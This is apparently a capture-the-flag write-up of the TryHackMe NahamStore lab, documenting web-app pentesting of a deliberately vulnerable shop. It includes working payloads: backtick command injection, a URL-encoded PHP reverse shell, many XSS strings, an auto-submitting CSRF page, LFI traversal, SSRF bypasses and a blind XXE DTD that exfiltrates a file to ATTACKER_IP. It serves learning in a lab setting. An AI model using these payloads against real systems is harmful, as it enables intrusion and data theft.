note: one of the most influential rooms I have done on THM, kudos to NahamSec.

# NahamStore ([room link](https://tryhackme.com/room/nahamstore))

```
this will be a long read and hopefully an interesting room. 

I will be using tools I have not used for some time and probably some new ones too!
```

**Let's go !**

### Briefing:
 - we are given nahamstore.thm, www.nahamstore.thm and something.nahamstore.thm as a start
 - we are to do a full pentest of all it's subdirectories and subdomains
 - there will be XSS, CSRF, IDOR, LFI, SSRF, XXE, RCE, SQLi and more to find and report on

# Recon

add `TARGET_IP something.nahamstore.thm www.nahamstore.thm nahamstore.thm` to our hosts file (sudo nano /etc/hosts)

nmapping nahamstore.thm, we discover this:

```
sudo nmap -sS -p- nahamstore.thm        

Starting Nmap 7.99 ( https://nmap.org ) at 2026-10-12 11:26 +0200
Nmap scan report for nahamstore.thm (TARGET_IP)
Host is up (0.028s latency).
rDNS record for TARGET_IP: something.nahamstore.thm
Not shown: 65532 closed tcp ports (reset)
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
8000/tcp open  http-alt
```

so we have to keep in mind to also try nahamstore.thm:8000/

some gobuster to dip our toes

`gobuster dir -u http://nahamstore.thm/ -w /usr/share/wordlists/dirb/common.txt -x js,php,txt`

unfortunately nothing usable comes up as robots.txt is empty and /uploads looks like this:
```
uploads              (Status: 301) [Size: 178] [--> http://127.0.0.1/uploads/]
```

this is weird, maybe dirsearch helps?

`dirsearch -u nahamstore.thm`

let's also try the higher port

`dirsearch -u nahamstore.thm:8000`

ohhh, nice  
[11:29:49] 302 -    0B  - /admin  ->  /admin/login                          
[11:29:49] 302 -    0B  - /admin/  ->  /admin/login                         
[11:29:49] 200 -    1KB - /admin/login                                      
[11:30:03] 200 -   30B  - /robots.txt 

now we `wfuzz`...

first we probe how the fuzzing will look and we will update our parameters accordingly: `wfuzz -u nahamstore.thm -w /usr/share/wordlists/dirb/common.txt -H "Host: FUZZ.nahamstore.thm"`

oki, too many not real sites with code 200 and 65 words (65W), let's disable those and also add 404 filtering just in case

`wfuzz -u nahamstore.thm -w /usr/share/wordlists/dirb/common.txt -H "Host: FUZZ.nahamstore.thm" --hc 404 --hw 65`

this gave us pretty good output with just about 10 things to go through, so we add all these to our hosts file

`TARGET_IP something.nahamstore.thm www.nahamstore.thm nahamstore.thm shop.nahamstore.thm stock.nahamstore.thm marketing.nahamstore.thm`

before we do so, let's get back to nahamstore.thm:8000 and look at /admin/login

I logged in with admin / admin

we can change some campaign site html, let's leave that for later

gobuster time
`--xl <length>` excludes length or range (eg. --xl 100-200)

`gobuster dir -u http://shop.nahamstore.thm -w /usr/share/wordlists/dirb/common.txt -t 40 -x js,php,txt --xl 194`

note that ffuf/wfuzz fit better in this situation

this one did not work well, because of the site having no actual content to go through

we also tried busting `stock.nahamstore.thm` but it was no use, looks like an intentional rabbit hole

now for marketing

`gobuster dir -u http://marketing.nahamstore.thm -w /usr/share/wordlists/dirb/common.txt -t 40 -x js,php,txt`

also not much...

I got myself a little hint that we should try buying something, so let's do that

we make an account, blah blah blah, get an order confirmation with a PDF receipt

this is where fun begins

#### command injection  
the pdf receipt request is very interesting

```
POST /pdf-generator HTTP/1.1
Host: nahamstore.thm
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Content-Type: application/x-www-form-urlencoded
Content-Length: 15
Origin: http://nahamstore.thm
Connection: keep-alive
Referer: http://nahamstore.thm/account/orders/4
Cookie: session=a86a7e01f2643aa383393750feb2aee8; token=2f0f02de46a7ddbf68d1f02b6c6c3946
Upgrade-Insecure-Requests: 1
Priority: u=0, i

what=order&id=4
```

here we can get execution through injecting eg. the id command by wrapping it in backticks

so the request would be
```
...

what=order&id=4`id`
```

response:  
Cannot find order: 4uid=33(www-data) gid=33(www-data) groups=33(www-data)

#### reverse shell
I tried injecting a bash revshell, did not work, then I tried URL encoding it, also did not work

lastly I tried php, also with URL encoding, which finally got us a shell as www-data

we used PHP exec (the IP is altered, please dont sue)

`php%20-r%20%27%24sock%3Dfsockopen%28%22999.999.999.999%22%2C7777%29%3Bexec%28%22sh%20%3C%263%20%3E%263%202%3E%263%22%29%3B%27`

have to upgrade:

`python3 -c 'import pty;pty.spawn("/bin/bash")'`

ctrl + z

`stty raw -echo;fg`

2x enter key

there is no easy win unfortunately, we can'ŧ run sudo and there are no easy cronjobs, no one is in home, no super interesting files - brutal realism hits hard

10 minute manual exloration...

they really love subdomains tho...

`cat /etc/hosts`

```
127.0.0.1       nahamstore.thm
127.0.0.1       www.nahamstore.thm
172.17.0.1      stock.nahamstore.thm
172.17.0.1      marketing.nahamstore.thm
172.17.0.1      shop.nahamstore.thm
172.17.0.1      nahamstore-2020.nahamstore.thm
172.17.0.1      nahamstore-2020-dev.nahamstore.thm
10.131.104.72   internal-api.nahamstore.thm
```

we will be exploring these subdomains now

our hosts file is expanding...

`TARGET_IP something.nahamstore.thm www.nahamstore.thm nahamstore.thm shop.nahamstore.thm stock.nahamstore.thm marketing.nahamstore.thm nahamstore-2020.nahamstore.thm nahamstore-2020-dev.nahamstore.thm internal-api.nahamstore.thm`

the first 2020 nahamstore seems to be dead

but the dev one not...

`dirsearch -u nahamstore-2020-dev.nahamstore.thm/`
```
302     0B   http://nahamstore-2020-dev.nahamstore.thm/api    -> REDIRECTS TO: /api/

200    47B   http://nahamstore-2020-dev.nahamstore.thm/api/
```

#### IDOR #1
so I continued with `dirsearch -u nahamstore-2020-dev.nahamstore.thm/api/`

we get:  
302 - 0B  - /api/customers  ->  /api/customers/

alright there seem to be missing GET/POST parameters, so we will whip up arjun

arjun did was not usable on this specific site, couldn't figure out why (weird unrelated python error)

anyways, the parameter name was obvious

`http://nahamstore-2020-dev.nahamstore.thm/api/customers/?customer_id=2`

we changed the ids to find some JJs social security number

now we are supposed to find XSS

# XSS

this room is wicked (as opposed to the usual "go here do that" philosophy of THM rooms), it's just "go find XSS, good luck"

### XSS at nahamstore.thm/

very funny thing, I tried injecting JS through the products' id parameter

```
http://nahamstore.thm/product?id=2`<script>alert("xss")</script>

the request URL encoded itself and ran the JS

http://nahamstore.thm/product?id=2`%3Cscript%3Ealert(%22xss%22)%3C/script%3E

but also, we got an SQL syntax error

You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near '` LIMIT 1' at line 1
```

upcoming parameter injection (JS, SQLi, bash) trial and error

i did only very basic tests on each of the following (failed attempts were not omitted for completeness)

#### site home

arjun -u http://nahamstore.thm/  
[+] Parameters found: r, q

was not able to inject these parameters, but...

the URL itself was not very well designed

```
http://nahamstore.thm/<script>alert("xss")</script>
```
success!

#### returns

arjun -u http://nahamstore.thm/returns  
[+] Extracted 2 parameters from response for testing: order_number, return_info  

not injectable in the URL, but the form itself is injectable:

return information form field looks like:

```js
<div>  
    <div><textarea class="form-control">USER_INPUT  
</textarea></div>  
</div>
```

so we will have to
- 1) close the textarea
- 2) close the div
- 3) inject our script
- 4) comment out the rest

input: 

```js
</textarea></div><script>alert("xss")</script>//
```

resulting code:

```js
<div>  
<textarea class="form-control"></textarea></div><script>alert("xss")</script>//  
</textarea>
</div>
```

succesful XSS!

I tried other fields, but they had strict limitations (drop-down menu, only numbers)

#### login and register

arjun -u http://nahamstore.thm/login/  
[+] Extracted 2 parameters from response for testing: login_password, login_email  

email accepted only emails and password field did not run our code  
---  
arjun -u http://nahamstore.thm/register/  
[+] Extracted 2 parameters from response for testing: register_password, register_email  

same as /login

#### search

`arjun -u http://nahamstore.thm/search`

[✓] parameter detected: q, based on: body length


we fortunately get the whole JS code handling this searching parameter, so...

var search = 'hello';

1) escape the single quote (to search for '')
2) end current line with a semicolon
3) put our code here
4) end our code line with a semicolon
5) comment out the server-added part `';` with `//`

clean escape:

```js

http://nahamstore.thm/search?q=';alert("xss");//

// what the code does:

var search = '';alert("xss");//';



```

```
more general escape query (also works):

http://nahamstore.thm/search?q=hoodie"';alert("xss");'"//

// what the code does:



```

#### basket - stored XSS


we intercepted a request to placing an order on http://nahamstore.thm/basket

we used User-Agent parameter to create stored XSS (shows when site is viewed)

```
POST /basket HTTP/1.1
Host: nahamstore.thm
User-Agent: <script>alert(origin)</script>
```

stored XSS stays on site: `http://nahamstore.thm/account/orders/4`


### XSS at marketing.nahamstore.thm

```

arjun -u http://marketing.nahamstore.thm/  
[✓] parameter detected: error, based on: body length

http://marketing.nahamstore.thm/?error=<script>alert("xss")</script>

works!



></div><script>alert("more xss")</script>//
```

# New try

I came back to this room after a while.

### new tools

we will also download some tools:

`meg` - send requests to multiple subdomains at once

installed via go (note: I have to do this before doing any go installs...  
echo "nameserver 8.8.8.8" | sudo tee /etc/resolv.conf )

`dalfox` - XSS scanner and fuzzing tool

sudo apt install dalfox

eg. `dalfox url <URL>`

we're looking for red "[V]", those will likely work

`XSStrike` - XSS scanner and fuzzing tool

sudo apt install xsstrike

eg. `python3 xsstrike.py -u '<URL>'`

we're looking for efficiency 100, those will likely work

### back at it

`export naham=http://nahamstore.thm` for cli purposes

`dalfox http://nahamstore.thm/returns`

```
WRN XSS found 1 XSS                                                                        
[POC][V][GET][path][inHTML] http://nahamstore.thm/%3Csvg%20onload=alert(1)%20class=dlxa77a9a2f%3E
  ├── Issue: XSS payload DOM object identified
  ├── Payload: <svg onload=alert(1) class=dlxa77a9a2f>
  ├── L38: , we couldn't find /<svg onload=alert(1) class=dlxa77a9a2f> anywhere</p>
  └── Confidence: high

INF scan completed in 1.200 seconds
```

insane tool, it works!

I tried dalfox on more pages and it found something everytime...

`dalfox http://nahamstore.thm`

```
[POC][V][GET][inHTML] http://nahamstore.thm/search?q=%27%3Balert%281%29%2F%2F
  ├── Issue: XSS payload DOM object identified
  ├── Payload: ';alert(1)//
  ├── L38: Search Results For "';alert(1)//"</h3>
  └── Confidence: high
[POC][V][GET][inHTML] http://nahamstore.thm/?q=%22%20onmouseover%3Dalert%281%29%20id%3Ddlx50f4fb6d%20x%3D%22                                                                                        
  ├── Issue: XSS payload DOM object identified
  ├── Payload: " onmouseover=alert(1) id=dlx50f4fb6d x="
  ├── L46: or Products" value="" onmouseover=alert(1) id=dlx50f4fb6d x="">
  └── Confidence: high

INF scan completed in 1.291 seconds
```

1 second.... it took me up to an hour manually to find one of these the last time I did it... this tool is bonkers

let's make sure we got all subdomains...

`locate seclists | grep subdomains`

`ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt -u http://nahamstore.thm -H "Host: FUZZ.nahamstore.thm" -fw 125`

yes, we have everything

```
www                     [Status: 301, Size: 194, Words: 7, Lines: 8, Duration: 29ms]
shop                    [Status: 301, Size: 194, Words: 7, Lines: 8, Duration: 31ms]
marketing               [Status: 200, Size: 2025, Words: 692, Lines: 42, Duration: 31ms]
stock                   [Status: 200, Size: 67, Words: 1, Lines: 1, Duration: 27ms]
```

we now are tasked to find a certain parameter, so we just scan all subdomains for params:

`arjun -i subdomains.txt`

```
[*] Scanning 0/9: http://something.nahamstore.thm
[*] Probing the target for stability
[!] No parameters were discovered.

[*] Scanning 1/9: www.nahamstore.thm
[-] www.nahamstore.thm is not a valid URL
[-] Skipped www.nahamstore.thm due to errors
[*] Scanning 2/9: http://nahamstore.thm
[*] Probing the target for stability
[+] Extracted 1 parameter from response for testing: q
[+] Parameters found: r, q       

[*] Scanning 3/9: http://shop.nahamstore.thm
[*] Probing the target for stability
[+] Extracted 1 parameter from response for testing: q
[+] Parameters found: q, r       

[*] Scanning 4/9: http://stock.nahamstore.thm
[*] Probing the target for stability
[+] Extracted 7 parameters from response for testing
[+] Parameters found: xml        

[*] Scanning 5/9: http://marketing.nahamstore.thm
[*] Probing the target for stability
[+] Parameters found: error      

[*] Scanning 6/9: http://nahamstore-2020.nahamstore.thm
[*] Probing the target for stability
[!] No parameters were discovered.

[*] Scanning 7/9: http://nahamstore-2020-dev.nahamstore.thm
[*] Probing the target for stability
[!] No parameters were discovered.

[*] Scanning 8/9: http://internal-api.nahamstore.thm
[*] Probing the target for stability
[!] No parameters were discovered.
```

www.nahamstore.thm just redirects to http://nahamstore.thm, so no problem that it did not work

hmm... the question was for another hidden param on shop (they say shop, but mean nahamstore.thm for some reason, as it redirects there), but we found just q and r...

both dalfox and xsstrike report no reflections...

hmmmmmm

`locate seclists | grep param`

```     
/usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt
/usr/share/seclists/Discovery/Web-Content/url-params_from-top-55-most-popular-apps.txt
```

we pass both to arjun, but it finds no new params...

we found some new stuff with dalfox by adding all query params we know:

`dalfox 'http://nahamstore.thm/id=2&added=1&discount=2'`

```
[POC][V][GET][inHTML] http://nahamstore.thm/id=2&added=1&discount=2?%3Csvg%20onload%3Dalert%281%29%20class%3Ddlx73dc5680%3E=1                                                                       
  ├── Issue: XSS payload DOM object identified
  ├── Payload: <svg onload=alert(1) class=dlx73dc5680>
  ├── L38: &added=1&discount=2?<svg onload=alert(1) class=dlx73dc5680>=1 anywhere</p>
  └── Confidence: high
[POC][V][GET][inHTML] http://nahamstore.thm/id=2&added=1&discount=2?any=%3Csvg%20onload%3Dalert%281%29%20class%3Ddlx73dc5680%3E                                                                     
  ├── Issue: XSS payload DOM object identified
  ├── Payload: <svg onload=alert(1) class=dlx73dc5680>
  ├── L38: ed=1&discount=2?any=<svg onload=alert(1) class=dlx73dc5680> anywhere</p>
  └── Confidence: high
[POC][V][GET][path][inHTML] http://nahamstore.thm/%3Csvg%20onload=alert(1)%20class=dlx73dc5680%3E
  ├── Issue: XSS payload DOM object identified
  ├── Payload: <svg onload=alert(1) class=dlx73dc5680>
  ├── L38: , we couldn't find /<svg onload=alert(1) class=dlx73dc5680> anywhere</p>
  └── Confidence: high
```

we can also do a deep scan (its very deep, atleast 

`dalfox url 'http://nahamstore.thm' --deep-scan`

WRN XSS found 104 XSS and all are [V], which means high confidence...

104 `[POC][V][GET][inHTML]` findings, all on the q parameter though...

examples

```
# basic
';alert(1)//
'-alert(1)-'
# DOM-based
" onmouseover=alert(1) id=... x="
# entity coding (filter bypass)
" onfocus&#61;alert(1)...
```

fun thing is basically all of the nahamstore URLs are vulnerable to this payload just added to the URL(without the quotes): "%3Csvg%20onload=alert(1)%20class=dlx0827d6de%3E"


### open redirect

how to find:
 - enumerate all parameters
 - look for "redirect", "redirect_url", or other like-named parameters
 - look carefully into register or login pages

we found it at nahamstore.thm with the "r" parameter

payload: http://nahamstore.thm/?r=https://www.google.com

got redirected to google.com. Note that we also tried to inject the "q" parameter, but it reflected on the searchbar (could hint at reflected XSS).

a similar thing to redirect is in basket

we can see this normally:

http://nahamstore.thm/account/addressbook?redirect_url=/basket

we will try putting the redirect_url somewhere else

it does not work so easily...

we have to actually fill out the whole form there (adress, name, ...) and then send it

so we were at the right place, but needed to go a bit further!

another example:

register page has these parameters found by arjun -u:

[+] Extracted 2 parameters from response for testing: register_password, register_email

but the site actually responded to manually adding the `redirect_url` parameter...

### CSRF

client-side means exploiting user's browser's functionality to perform actions on behalf of the user without their consent

eg. an attacker can send an http request as a victim

prevented using unique + unpredictable CSRF tokens (eg. csrf_token field on NahamStore)

this means to find CSRF, we will be mainly looking for csrf tokens and figuring out their weaknesses

usually we will do this as a logged in user, so we will register first (on http://nahamstore.thm

we will also start up BurpSuite and configure Scope -> check Use advanced scope control -> Add -> Host or IP range: nahamstore -> Ok -> Yes

now we turn on foxyproxy to route through burp (do not turn on intercept in BurpSuite yet) and this will log our requests (in Proxy -> HTTP history).

we will now try to make changes to our account:
 - change email
 - change password
 - maybe even "disable account"... or logout - later

let's change our email and password, so it gets logged...

password change:

```
POST /account/settings/password HTTP/1.1
...
Origin: http://nahamstore.thm
Connection: keep-alive
Referer: http://nahamstore.thm/account/settings/password
Cookie: session=a046598d5963fe18a5f558602b1d8091; token=08ab379d97fa549e88974f4cd3ea9a78
Upgrade-Insecure-Requests: 1
Priority: u=0, i

change_password=admin123
```

this site has no CSRF protection at all! we can just 

email change:

```
POST /account/settings/email HTTP/1.1
...
Origin: http://nahamstore.thm
Connection: keep-alive
Referer: http://nahamstore.thm/account/settings/email
Cookie: session=a046598d5963fe18a5f558602b1d8091; token=08ab379d97fa549e88974f4cd3ea9a78
Upgrade-Insecure-Requests: 1
Priority: u=0, i

csrf_protect=eyJkYXRhIjoiZXlKMWMyVnlYMmxrSWpvMExDSjBhVzFsYzNSaGJYQWlPaUl4TnprNE5EYzNPVFkxSW4wPSIsInNpZ25hdHVyZSI6IjkwMmI4ZjkxZWRhMTkyMmFhZmM5ZGE2NmQzNGUzYjkzIn0%3D&change_email=admin%40email.com
```

this is much more interesting...

the csrf_protect is just URL encoded base64 text ([in cyberchef](https://gchq.github.io/CyberChef/#recipe=URL_Decode(true)From_Base64('A-Za-z0-9%2B/%3D',true,false)&input=ZXlKa1lYUmhJam9pWlhsS01XTXlWbmxZTW14clNXcHZNRXhEU2pCaFZ6RnNZek5TYUdKWVFXbFBhVWw0VG5wck5FNUVZek5QVkZreFNXNHdQU0lzSW5OcFoyNWhkSFZ5WlNJNklqa3dNbUk0WmpreFpXUmhNVGt5TW1GaFptTTVaR0UyTm1Rek5HVXpZamt6SW4wJTNE):

>{"data":"eyJ1c2VyX2lkIjo0LCJ0aW1lc3RhbXAiOiIxNzk4NDc3OTY1In0=","signature":"902b8f91eda1922aafc9da66d34e3b93"}

decoding the data (base64), we get:

>{"user_id":4,"timestamp":"1798477965"}

wait, that timestamp is very familiar... [UNIX time now](https://time.is/Unix_time)

that means we can likely forge the whole csrf protection...

but wait, first, we will try to just remove it (like in JWT, where you put algorithm: none)

we send our request again without the csrf_protect field... and it works!

let's tamper with the field now

to be honest, we can also just see the csrf_field decoded in burp in Repeater's Inspector (lol)

we can directly apply changes and it will make them for us, nice!

I tried a few times, but we got "Invalid Security Token" every time...

I was unable to bypass this header, but we can actually make a working "exploit" with this CSRF generator (we do not have moneyz for BurpSuite Pro, which would do this)

(https://csrfshark.github.io/app/), save it as html and then open it in browser (eg.`firefox csrf_poc.html`) to open it. You can also run it straight in your browser, but we want more.


We can add a script tag at the end to make it autosubmit. Now if the victim opens a site with this html, their email will be automatically changed (we will demonstrate this by opening the html file in our brower). This is much more dangerous.

```html
<!DOCTYPE html>
<html lang="en">
	<body>
		<h1>Form CSRF PoC</h1>
		<form method="POST" action="http://nahamstore.thm/account/settings/email">
			<input type="hidden" name="change_email" value="peter@test.com">
			<input type="submit" value="Submit Request">
		</form>
	</body>
<script>
	document.forms[0].submit();
</script>
</html>


```

nice!

note: I also found this site [payload playground - csrf](https://payloadplayground.com/generators/csrf), which does all this work for us (haha)

this site, [payload playground](https://payloadplayground.com/tools) is absolutely insane ngl.

it has:
 - tools
 - cheatsheets
 - generators
 - other useful stuff for pentesting (actually useful things, I am not kidding)
 - some AI integration I don't understand (mainly for paid users)

some are basic, but most are very useful

### IDOR

the best tactic would be to create 2 users and try to reach one another's data via IDOR (also keeps the pentest contained and within scope). Not all situations allow for this though (eg. get only 1 account or none), so we will try from just 1 account for now.

again we're looking mainly at an authenticated user reaching the data of another authenticated user

so functionality like
 - IDs belonging to users' data: eg. order_id/order_number, user_id, ...
 - some cookies specific to a user: eg. user_cookie, session, ...

ideally in plaintext or weakly encrypted (not hashed - even though a weak hash could also be broken, eg. by known plaintext attack)

here we will be focusing on orders

we created an order and generated a pdf receipt - we captured that

pdf generation
```
...
Referer: http://nahamstore.thm/account/orders/4
Cookie: token=b8bfb911a46b833ed97add4627198806; session=375b730b1b24156cebdc02ab80c72d2c
Upgrade-Insecure-Requests: 1
Priority: u=0, i

what=order&id=4
...
```

we can see orders/4 and the id=4 at the end. This is our actual order ID, which we will test for IDOR.

also, the "what" parameter seems interesting, but is probably a rabbithole...

first instinct is to try accessing another order in URL:

http://nahamstore.thm/account/orders/1

this fails

we try resending the pdf-generator request and get back "Missing POST parameters". We already got code execution, but IDOR doesn't work here.

next we try the adessbook - we will request to change our adress and then try and intercept and modify that to change the address of another user, or to view it.

the request has these params:

```
new_address_title=Mr&new_address_fname=awdwad&new_address_lname=dwadbu&new_address_line1=obibo&new_address_line2=ioi&new_address_line3=oni&new_address_state=oioon&new_address_zipcode=12345
```

again, this would be more towards other things than IDOR...

Returns is interesting - we have an order number in the form here, which we can tamper with

when viewing the order we also get a new "auth" parameter, which we confirm is vulnerable to XSS...

dalfox url "http://nahamstore.thm/returns/10?auth=d3d9446802a44259755d38e6d163e820"

I tried all sorts of IDOR (the '10' before the '?' is our order number), but page was not found. We would need another auth for this to work.

so we will come back to the pdf generator

Order does not belong to this user_id

we try a user_id parameter, but quickly find out that order id != user id, so we have to fuzz it

we will use BurpSuite Intruder for a cluster bomb attack

```
POST /pdf-generator HTTP/1.1
Host: nahamstore.thm
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Content-Type: application/x-www-form-urlencoded
Content-Length: 25
Origin: http://nahamstore.thm
Connection: close
Referer: http://nahamstore.thm/account/orders/4
Cookie: token=7e697ff807271318983c38758646aafe; session=375b730b1b24156cebdc02ab80c72d2c
Upgrade-Insecure-Requests: 1
Priority: u=0, i

what=order&id=4&user_id=4
```

we will try numbers from 0 to 10, each for each position (so 121 tries)

everything returns status 200, so...

from the requests, we can infer that:
 - length 306 requests are non-existant orders
 - length 10627 for "Order does not belong to this user_id"
 - length >26000 for real orders
 
but I only got my own orders back...

the problem was 1 character - but the second "&", which should've been url-encoded (to "%26"). I spent 20 minutes of my life figuring that out :-)

note: the first "&" was no problem, just the second. This is because the parameter user_id is being "smuggled inside" the value of the id parameter. Not url-encoding the second "&" makes it a new parameter, which does not cause IDOR.

we do the attack again (with just the one change) and it works as expected.

we got all the info we needed, and combined with the other IDOR, we could easily do very persuasive phishing, as we have the customers' email, name, full adress and SSN

### LFI

we clicked through the whole site to discover requests which contain something with files

The only thing heavily associated with files was the request for the product images

http://nahamstore.thm/product/picture/?file=c10fc8ea58cb0caef1edbc0949337ff1.jpg

lets try to go to another file...

manually, I couldn't infer the filtering logic, so we used seclists LFI payloads with ffuf

`locate LFI` - and we find our wordlist

`ffuf -w /usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt -u http://nahamstore.thm/product/picture/?file=FUZZ`

we found that we get a lot of size 19 responses, so we filter them out

`ffuf -w /usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt -u http://nahamstore.thm/product/picture/?file=FUZZ -fs 19`

this was extremely easy to do and we found our LFI payloads with size 45, all of the same type of filter bypass

```
....//....//....//....//....//etc/passwd [Status: 200, Size: 45, Words: 9, Lines: 1, Duration: 104ms]
....//....//....//....//....//....//etc/passwd [Status: 200, Size: 45, Words: 9, Lines: 1, Duration: 110ms]
....//....//....//....//....//....//....//....//etc/passwd [Status: 200, Size: 45, Words: 9, Lines: 1, Duration: 112ms]
....//....//....//....//....//....//....//etc/passwd [Status: 200, Size: 45, Words: 9, Lines: 1, Duration: 114ms]
```

it looks like this will be how we bypass the filter... but no win yet, as these are "you do not have access to this file" responses - this means we likely got through but we're not done

we change it to lfi/flag.txt which we're supposed to steal

http://nahamstore.thm/product/picture/?file=....//....//....//....//....//lfi/flag.txt

we get "cannot be displayed because it contains errors"...

don't panic. This can be a basic display error, as it is text, not an image

`curl "http://nahamstore.thm/product/picture/?file=....//....//....//....//....//....//lfi/flag.txt"`

we get our flag!

note: we can only access life/flag.txt, so we end here

### SSRF

`SSRF` = making the server fetch something we want

we could be looking at any places, where the app loads an URL, but we will start with some common places...

we will be looking at parameters in URL/POST parameters like:
 - eg. url=, server=, host=, path=, image=, next=, redirect=

basically, any functionality that has to call another server
 - eg. checking stock/inventory, image download, import from a URL, redirection/communication to an external service
 
we are expecting this vulnerability somewehere on the http://nahamstore.thm site, so we have a plan:

workflow
 - make sure you have burpsuite on and set target scope (advanced) to "nahamstore"
 - turn on foxyproxy
 - make sure your Target -> Site map is recording traffic and building the map
 - click on every link on every page on nahamstore.thm like a maniac. Everything.
 - open site map in burpsuite
 - check for any functionality/site parts which could hint towards calling some resource
 - with your candidates, click on the requests and check for parameters like we described
 - win big
 
we did exactly that

```
POST /stockcheck HTTP/1.1
Host: nahamstore.thm
...
X-Requested-With: XMLHttpRequest
Origin: http://nahamstore.thm
Connection: keep-alive
Referer: http://nahamstore.thm/product?id=2
Cookie: session=a851daa8170832e928e54178b889397b

product_id=2&server=stock.nahamstore.thm
```

server parameters calls for SSRF...

we tried a few basic payloads, but it seems it only likes calling to it's own stock...

everything else - "Server invalid"

to be sure, we also did `nc -lvnp 7777` and requested for our own server (invalid does not mean not requested), but it did not try to connect

so we move on to real payloads from our friends at [payload playground](https://payloadplayground.com/cheatsheets/ssrf) (pls sponsor me)

this one gets a wierd response

product_id=2&server=stock.nahamstore.thm#@http://ATTACKER_IP:7777/

```
HTTP/1.1 200 OK
...
{"server":"stock.nahamstore.thm","endpoints":[{"url":"\/product"}]}
```

requesting product we get the same thing as just searching for it - so no escalation

we also tried this payload, which fetches the server

product_id=2&server=stock.nahamstore.thm@127.0.0.1#

this is much better, so we can go further

we fuzzed for internal subdomains, which caused us to become softlocked

we needed to switch to curl, as we keep getting 504 gateway timeouts

we also utilize our prior knowledge to try for this internal api:

`curl -X POST 'http://nahamstore.thm/stockcheck' -d 'product_id=2&server=stock.nahamstore.thm@internal-api.nahamstore.thm#'`

even curl gets timeouts now, so we're locked out fully

everything else works though...

I tried this many many more times, restarting the machine each time and looking at a few videos + reading 5 writeups, but the path was same everywere and it just did not work on my machine, so I give this up...

after this would work, we were supposed to request /orders api and find some order_id s and view peoples' credit card infos :-(

### XXE

`XXE` = XML external entity injection

how not to do it:

#### dummy try

we used our site map from the last task and enumerated parameters with arjun, finding an "xml" param

http://stock.nahamstore.thm/stockcheck?xml=  
http://stock.nahamstore.thm/api?xml=

...

`ffuf -w /usr/share/seclists/Fuzzing/XML-FUZZ.txt -u http://stock.nahamstore.thm/stockcheck?xml=FUZZ -mc all`

we got only 404s with all of these...

**cause this is not how XXE works...**

#### how XXE works

external entities use the keyword "SYSTEM" to specify URI source, eg. file:///etc/passwd. When a parser processes an XML containing entities, it replaces the place where we defined the entity with contents of the resource at the URI (eg. the passwd file contents).

also, it's not "inject the URL", the injection is in a POST request's data and looks like this: [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XXE%20Injection#detect-the-vulnerability)

we can either read on payloads from a source like [payloads-all-the-things XXE](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XXE%20Injection) - highly recommend, especially to get more context (we will utilize this for blind XXE later)

or we can utilize an [XXE generator](https://payloadplayground.com/generators/xxe)

our base payload will be to read /flag.txt with:

```
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE data [
  <!ENTITY xxe SYSTEM "file:///flag.txt">
]>
<data>&xxe;</data>
```

note:
 - `SYSTEM` to specify URI source,
 - `"file:///flag.txt` is what is to be fetched
 - `&xxe` is the place where the entity is used (where the fetched content is displayed)


it can be utilized to read files (our payload), SSRF, DDoS, etc.

we need to find something that parses XML in some way


#### first XXE

we find an XML processing logic in stock.nahamstore.thm/product/1 endpoint

we found the ?xml URL parameter, and sending this:

```
POST /product/1?xml= HTTP/1.1
Host: stock.nahamstore.thm
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
...
Referer: http://nahamstore.thm/
...
Content-Type: application/x-www-form-urlencoded


```

we first get this response:

```html
<?xml version="1.0"?>
<data><error>Invalid XML supplied</error></data>
```

this means the endpoint processes xml, and does something with user-supplied XML

so we add our payload

```
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE data [
  <!ENTITY xxe SYSTEM "file:///flag.txt">
]>
<data>&xxe;</data>
```

response: **"X-Token not supplied"**

we try adding an X-Token header, but that doesn't change anything

this means it must be added somewhere in the XML payload then...

```
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE data [
  <!ENTITY xxe SYSTEM "file:///flag.txt">
]>
<data><X-Token>&xxe;</X-Token></data>
```

this one works!

#### Blind XXE

xlsx is kind of a ZIP archive containing XML files. This means if we unzip xlsx, insert an XXE payload and zip it back, we should be golden.

we will utilize [payloads-all-the-things XXE inside XLSX](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XXE%20Injection#xxe-inside-xlsx-file) - highly recommend you to read this for a more detailed explanation of the payloads.

why am I saying all this?

we found http://nahamstore.thm/staff, where we're allowed to **only** upload XLSX (timesheets)

that sound too good to pass on, so we will exploit it...

we follow the [payloads-all-the-things XXE inside XLSX](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XXE%20Injection#xxe-inside-xlsx-file) guide 

the only problematic thing is my libreoffice refused to work, so I had to download an xlsx sample (never do this at home...)

but afterwards, everything went well:

`7z x -oXXE xxe.xlsx`

we `cd XXE/xl` and replace workboox.xml with our version

```
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<!DOCTYPE cdl [<!ELEMENT cdl ANY ><!ENTITY % asd SYSTEM "http://ATTACKER_IP:7777/xxe.dtd">%asd;%c;]>
<cdl>&rrr;</cdl>
<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">
```

then we make a new file, `nano xxe.dtd` in the same directory with:

```
<!ENTITY % d SYSTEM "file:///flag.txt">
<!ENTITY % c "<!ENTITY rrr SYSTEM 'http://ATTACKER_IP:7777/%d;'>">
```

we then cd back to XXE/ and `zip -r ../exploit.xlsx *`

